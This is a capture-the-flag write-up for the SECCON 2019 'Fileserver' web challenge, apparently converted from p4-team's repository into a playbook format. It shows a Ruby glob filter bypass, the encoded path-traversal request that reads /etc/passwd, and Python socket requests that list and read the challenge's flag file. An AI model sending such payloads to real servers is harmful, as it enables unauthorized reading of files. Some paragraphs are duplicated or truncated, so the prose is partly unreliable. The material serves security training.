# Fileserver (web, 345p, 39 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-78681491611C1FED`
> Repository: p4-team/ctf
> Original path: 2019-10-19-seccon/fileserver/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-10-19-seccon/fileserver/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2019 10 19 Seccon
**Difficulty:** 

## Description

The check is: What seems odd is that: It allows for {}[] as long as they're not paired It looks only at the first bad char it finds The loop, a bit confusingly, goes over the forbidden chars in order, and on the data! This means if you start your payload with { but you have * at the very end, it will first find the * The last point can be used to break this protection -> the order of {} and [] is set in such a way that if we send payload {[} then the script will first find [ and check if it's paired or not, and we're free to use as many {} as we want.

## Concept

The check is: What seems odd is that: It allows for {}[] as long as they're not paired It looks only at the first bad char it finds The loop, a bit confusingly, goes over the forbidden chars in order, and on the data! This means if you start your payload with { but you have * at the very end, it will first find the * The last point can be used to break this protection -> the order of {} and [] is set in such a way that if we send payload {[} then the script will first find [ and check if it's paired or not, and we're free to use as many {} as we want.

## Objective

Reproduce the documented solution for Fileserver (web, 345p, 39 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bad char check
- Arbitrary file read
- Listing directories
- Final payload

## Tools

netcat, python, file

## Phases

### analysis: Bad char check

The check is: What seems odd is that: It allows for {}[] as long as they're not paired It looks only at the first bad char it finds The loop, a bit confusingly, goes over the forbidden chars in order, and on the data! This means if you start your payload with { but you have * at the very end, it will first find the * The last point can be used to break this protection -> the order of {} and [] is set in such a way that if we send payload {[} then the script will first find [ and check if it's pa

```ruby
def is_bad_path(path)
  bad_char = nil

  %w(* ? [ { \\).each do |char|
    if path.include? char
      bad_char = char
      break
    end
  end

  if bad_char.nil?
    false
  else
    # check if brackets are paired
    if bad_char == ?{
      path[path.index(bad_char)..].include? ?}
    elsif bad_char == ?[
      path[path.index(bad_char)..].include? ?]
    else
      true
    end
  end
end
```

### analysis: Arbitrary file read

Remeber, this still has to be some valid path, so having [ doesn't seem so great, but curly braces denote alternative in glob. This means we can use path /{[,p}ublic/index.html and it will work just fine for us. The server looks for path like: So strips the first /, and the webserver strips any additional / we place, however if we do /{[,/} the inner one will not be stripped! This way we gain arbitrary file read, since we can just send: GET /{[,/}etc/passwd (encoded as GET /%7b%5b,/%7detc/passwd

```ruby
payload=req.path[1..]
  matches = Dir.glob(payload)
```

### analysis: Listing directories

The last part is probably the hardest one, how to list the /tmp/flags directory to learn the flag file name? We were considering first to use something like arbitrary file read payload we have with suffix {a,b,c,d...} multiplied by the number of characters in flag file name, but the GET request was waaay too long. Now we need to focus on the: The server allows for directory listing, but it includes a . at the front, and we can't put any . ourselves so somehow bypass it with traversal. So we can

```ruby
if req.path.end_with? '/'
    if req.path.include? '.'
      raise BadRequest
    end

    path = ".#{req.path}*"
    files = Dir.glob(path)
    res['Content-Type'] = 'text/html'
    res.body = ERB.new(File.read('index.html.erb')).result(binding)
    next
  end
```

### analysis: Final payload

Finally we can do: To get the flag file name and then To read the flag <REDACTED_FLAG>

```python
s = nc("fileserver.chal.seccon.jp", 9292)
    s.sendall("GET /%00/tmp/flags/ HTTP/1.0\r\nConnection: close\r\n\r\n")
    print(s.recv(9999))
    print(s.recv(9999))
```

### analysis: Final payload (command 2)

Finally we can do: To get the flag file name and then To read the flag <REDACTED_FLAG>

```python
s = nc("fileserver.chal.seccon.jp", 9292)
    s.sendall("GET /%7b%5b,/%7dtmp/flags/MMnHIU0fofiPdL1HlJkyQgDu4O8YNERR.txt HTTP/1.0\r\nConnection: close\r\n\r\n")
    print(s.recv(9999))
    print(s.recv(9999))
```

## Source

- Repository: `p4-team/ctf`
- Path: `2019-10-19-seccon/fileserver/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-10-19-seccon/fileserver/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
